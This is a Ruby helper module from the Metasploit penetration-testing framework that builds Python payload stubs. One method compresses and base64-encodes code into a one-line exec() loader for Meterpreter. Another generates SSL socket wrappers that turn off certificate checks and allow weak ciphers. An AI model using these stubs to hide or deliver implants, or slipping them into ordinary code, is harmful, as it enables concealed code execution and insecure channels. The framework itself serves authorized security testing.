# -*- coding: binary -*-

module Msf::Payload::Python
  # Mark the payload as dynamic, as the zlib compression with a single char change can lead to size changes even if the original payload is the same length
  ForceDynamicCachedSize = true

  SSL_VERSIONS = {
    'TLS1' => 'TLSv1',
    'TLS1.1' => 'TLSv1_1',
    'TLS1.2' => 'TLSv1_2'
  }.freeze

  #
  # Encode the given python command in base64 and wrap it with a stub
  # that will decode and execute it on the fly. The code will be condensed to
  # one line and compatible with all Python versions supported by the Python
  # Meterpreter stage.
  #
  # @param python_code [String] The python code to execute.
  # @return [String] Full python stub to execute the command.
  #
  def self.create_exec_stub(python_code)
    # Encoding is required in order to handle Python's formatting
    payload = Rex::Text.encode_base64(Rex::Text.zlib_deflate(python_code))
    b64_stub = "exec(__import__('zlib').decompress(__import__('base64').b64decode(__import__('codecs').getencoder('utf-8')('#{payload}')[0])))"
    b64_stub
  end

  def py_create_exec_stub(python_code)
    Msf::Payload::Python.create_exec_stub(python_code)
  end

  # Generate a Python snippet that wraps +in_var+ (a raw socket) into an SSL socket
  # stored in +out_var+, compatible with Python 2.6 through 3.14+.
  #
  # The snippet is self-contained: it begins with its own `import ssl` so callers need not
  # import ssl under any particular name. Python's import machinery makes redundant imports
  # a no-op, and `import` is valid at any indentation level.
  #
  # Uses ssl.wrap_socket when available (Python 2.6-3.11), falling back to SSLContext with a
  # getattr chain for the protocol constant (Python 3.12+ where wrap_socket was removed).
  # Explicit TLS 1.0/1.1 pins select the legacy cipher policy required by OpenSSL 3+ and
  # rebuild the pinned context if the runtime rejects that policy.
  #
  # @param in_var [String] name of the raw socket variable
  # @param out_var [String] name to assign the SSL socket to (defaults to in_var)
  # @param indent [String] prefix for each generated line (e.g. "\t\t" inside a retry loop)
  # @return [String] Python snippet ending with a newline
  def self.ssl_wrap_socket_stub(in_var, out_var = nil, indent: '', ssl_version: nil)
    out_var ||= in_var
    python_version = SSL_VERSIONS[ssl_version.to_s.upcase]
    if python_version
      client = "getattr(ssl,'PROTOCOL_TLS_CLIENT',getattr(ssl,'PROTOCOL_TLS',ssl.PROTOCOL_SSLv23))"
      if %w[TLSv1 TLSv1_1].include?(python_version)
        "#{indent}import ssl\n" \
        "#{indent}try:#{out_var}=ssl.wrap_socket(#{in_var},ssl_version=getattr(ssl,'PROTOCOL_#{python_version}'),ciphers='DEFAULT:@SECLEVEL=0')\n" \
        "#{indent}except (ssl.SSLError,TypeError):#{out_var}=ssl.wrap_socket(#{in_var},ssl_version=getattr(ssl,'PROTOCOL_#{python_version}'))\n" \
        "#{indent}except AttributeError:\n" \
        "#{indent}\tif hasattr(ssl,'TLSVersion'):\n" \
        "#{indent}\t\tv=getattr(ssl.TLSVersion,'#{python_version}')\n" \
        "#{indent}\t\tu=#{client}\n" \
        "#{indent}\t\tc=ssl.SSLContext(u)\n" \
        "#{indent}\t\tc.minimum_version=c.maximum_version=v\n" \
        "#{indent}\t\ttry:c.set_ciphers('DEFAULT:@SECLEVEL=0')\n" \
        "#{indent}\t\texcept ssl.SSLError:\n" \
        "#{indent}\t\t\tc=ssl.SSLContext(u)\n" \
        "#{indent}\t\t\tc.minimum_version=c.maximum_version=v\n" \
        "#{indent}\t\tc.check_hostname=False\n" \
        "#{indent}\t\tc.verify_mode=ssl.CERT_NONE\n" \
        "#{indent}\t\t#{out_var}=c.wrap_socket(#{in_var})\n" \
        "#{indent}\t\tdel v,u,c\n" \
        "#{indent}\telse:#{out_var}=ssl.wrap_socket(#{in_var})\n"
      else
        "#{indent}import ssl\n" \
        "#{indent}try:#{out_var}=ssl.wrap_socket(#{in_var},ssl_version=getattr(ssl,'PROTOCOL_#{python_version}'))\n" \
        "#{indent}except AttributeError:#{out_var}=(lambda c,v:(setattr(c,'check_hostname',False),setattr(c,'verify_mode',ssl.CERT_NONE),setattr(c,'minimum_version',v),setattr(c,'maximum_version',v),c.wrap_socket(#{in_var}))[-1])(ssl.SSLContext(#{client}),getattr(ssl.TLSVersion,'#{python_version}')) if hasattr(ssl,'TLSVersion') else ssl.wrap_socket(#{in_var})\n"
      end
    else
      "#{indent}import ssl\n" \
      "#{indent}try:#{out_var}=ssl.wrap_socket(#{in_var})\n" \
      "#{indent}except:#{out_var}=(lambda c:(setattr(c,'check_hostname',False),setattr(c,'verify_mode',ssl.CERT_NONE),c.wrap_socket(#{in_var}))[-1])(ssl.SSLContext(getattr(ssl,'PROTOCOL_TLS_CLIENT',getattr(ssl,'PROTOCOL_TLS',ssl.PROTOCOL_SSLv23))))\n"
    end
  end

  def py_ssl_wrap_socket(in_var, out_var = nil, indent = '', ssl_version: nil)
    Msf::Payload::Python.ssl_wrap_socket_stub(in_var, out_var, indent: indent, ssl_version: ssl_version)
  end

end
